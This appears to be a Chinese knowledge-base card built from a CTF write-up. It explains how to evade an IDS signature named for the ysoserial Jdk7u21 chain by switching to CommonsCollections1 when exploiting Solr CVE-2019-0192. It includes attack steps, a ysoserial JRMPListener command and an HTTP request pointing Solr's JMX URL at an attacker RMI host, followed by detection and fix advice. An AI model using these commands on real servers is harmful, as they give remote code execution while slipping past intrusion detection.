---
id: web-java-deserialization-ysoserial-gadget-chain-switch-ids-signature-bypass
title: 反序列化 payload 绕过按 gadget 链命名的 IDS 签名：签名匹配 ysoserial Jdk7u21 类序列时，改选目标 classpath 可用的其它链（如 CommonsCollections）
type: scenario
domain: web
path: web/java/deserialization
technique: ysoserial-gadget-chain-switch-ids-signature-bypass
tags:
- java
- deserialization
- ysoserial
- gadget-chain
- ids-bypass
- signature-bypass
- solr
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1300
  verified_at: '2026-12-15T11:19:10+08:00'
  notes: 已对照原文及7张图核对：04.png Java 序列化 hex（ac ed 00 05 ... java.util.LinkedHashSet ... TemplatesImpl）、03.png Solr 5.3.0 仪表盘、签名名 ATTACK [PTsecurity] Java Object Deserialization RCE POP Chain (ysoserial Jdk7u21)、Jdk7u21 仅用 JDK 标准类而 CommonsCollections1 用 CC 3.1 类、5 人解出均与原文一致；卡内 Solr set-property HTTP 请求与 JRMPListener 命令为关联卡同源机制补例、原文未直接给出，已标注同源；原文未写 CVE，卡 cve 留空（正文提及 CVE-2019-0192 属公开对应）；无受影响版本；无 sources、无赛事名、domain=web 与 path 第一段一致。
url: /docs/web/java/deserialization/web-java-deserialization-ysoserial-gadget-chain-switch-ids-signature-bypass/
draft: false
kb_aliases:
- 换 gadget 链绕过 IDS
- Jdk7u21 签名绕过
- CommonsCollections 绕 Jdk7u21 签名
- ysoserial 链选择
- 反序列化链名签名绕过
- Java Object Deserialization POP Chain 签名绕过
---

## 一句话结论

基于类序列的 IDS 反序列化签名常常只命名/匹配某一条具体 gadget 链（原文规则名即 `Java Object Deserialization RCE POP Chain (ysoserial Jdk7u21)`，匹配 Jdk7u21 链路里的 HashSet/TemplatesImpl 等类序列）；而 ysoserial 有约 30 条链、由目标 classpath 上的库决定可用哪条——换成目标 classpath 上存在依赖的另一条链（如 Apache Commons Collections 3.1 的 CommonsCollections1）后，序列化字节流不再含该签名特征，反序列化照常执行，从而绕过签名。

## 原理

- **反序列化流量按链特征区分**：ysoserial 各 gadget 链序列化出的对象流（hex 开头 `ac ed 00 05 ...`）包含不同的类描述符——Jdk7u21 只用 JDK 7u21 的标准类（`java.util.LinkedHashSet`/`java.util.HashSet` + `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 等）；CommonsCollections1 用的是 Commons Collections 3.1 的类。原文 hex dump 就是典型的 `ac ed 00 05 73 72 00 17 java.util.LinkedHashSet ... TemplatesImpl`。
- **签名按链名匹配**：原文 IDS 规则 `ATTACK [PTsecurity] Java Object Deserialization RCE POP Chain (ysoserial Jdk7u21)`——签名匹配 Jdk7u21 的类序列（特征字节），而不是通用的反序列化格式。
- **payload 可替换**：`Jdk7u21` 只是 30 种 payload 之一，选哪条取决于被攻击服务里有的库。把链改成目标 classpath 上有依赖、且 IDS 没有签名的其它链（如 CommonsCollections），生成的序列化数据不含 Jdk7u21 特征 → 签名不命中；服务端反序列化后执行同样命令。
- **场景（Solr CVE-2019-0192）**：Solr 5.3.0 的 `set-property jmx.serviceUrl` 把 Solr 的 JMX 连接指向攻击者 RMI 服（JRMPListener 返回序列化对象）触发反序列化；用 Jdk7u21 被上述签名拦，换链后通过 → shell → flag（原文 5 名参与者解决）。
- **成立根源**：IDS 的签名是"逐链"黑名单式特征匹配（覆盖不全），而反序列化利用的终点可换链，只要目标 classpath 有相应依赖且链可用。

## 触发条件

- 目标存在反序列化入口（如 Solr 的 jmx.serviceUrl/JRMP 触发点），能投递恶意序列化对象；
- IDS 只对特定 gadget 链（如 Jdk7u21）有签名，缺乏通用 Java 反序列化检测（魔数+危险类/出站类加载行为）；
- 目标 classpath 有另一条可用 gadget 链的依赖（Commons Collections、ROME 等）；
- 攻击者可用 ysoserial（或其修改版）生成所选链 payload。

## 利用步骤

1. 直接使用 Jdk7u21 的现成利用（JRMPListener 等）发往目标，观察 IDS 报 `ysoserial Jdk7u21` 签名被拦。
2. 看目标依赖/版本确定可用替代链（Solr 常带 commons-collections / rome 等，视版本而定）。
3. 用同入口换链重打（例如 CommonsCollections 链），payload 的类序列变化、不再命中签名。
4. 服务端反序列化执行命令，读取结果/flag。

## PoC

原文场景中换链即可：

```text
# 被签名拦住的链（规则名直接写着）
ATTACK [PTsecurity] Java Object Deserialization RCE POP Chain (ysoserial Jdk7u21)

# 绕过：换目标 classpath 上存在依赖的其它 ysoserial 链，如 CommonsCollections
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1617 CommonsCollections1 "id"
```

入口侧（Solr CVE-2019-0192 的 set-property，同源机制见关联卡）：

```text
POST /solr/<core>/config HTTP/1.1
Content-Type: application/json

{"set-property":{"jmx.serviceUrl":"service:jmx:rmi:///jndi/rmi://<attacker>:1099/jmxrmi"}}
```

## 变体与关联

- 同源漏洞机制（Solr CVE-2019-0192 set-property→JMX→JRMP 反序列化）：[[web-java-component-solr-cve-2019-0192-jmx-serviceurl-jndi-deserialization]]。
- 同类"按 payload 特征拦截 → 换 payload/变体绕过"：[[web-java-framework-struts2-ognl-waf-bypass-dollar-brace-plus-concat]]；同文其它签名绕过：[[pentest-ad-dcerpc-samr-alter-context-ids-bypass]]、[[pentest-c2-dnscat2-dns-label-response-signature-bypass]]。
- 变体：同一链不同利用方式（如 CommonsCollections1/3/5/6，视 Java/commons-collections 版本）；换 JRMP 为其它反序列化投递入口；对序列化类名做 runtime 混淆的变体需另议。

## 检测与防御

- 检测/防御侧：反序列化流量检测不要只列具体链名——通用特征包括 `ac ed 00 05`（Java 序列化魔数）/ Base64 `rO0AB`、危险类名（TemplatesImpl、InvokerTransformer、AnnotationInvocationHandler 等）、反序列化后的出站连接与派生进程；顺序与上下文结合（JRMP/LDAP/RMI 会话中出现序列化流）。
- 修复：Solr 升级/限制 Config API（set-property）权限、移除不必要的反序列化依赖；Java 反序列化过滤器（JEP 290 objectInputFilter）白名单。
- 说明：原文的绕过是针对"按链名特征"的弱签名，不针对通用反序列化检测。
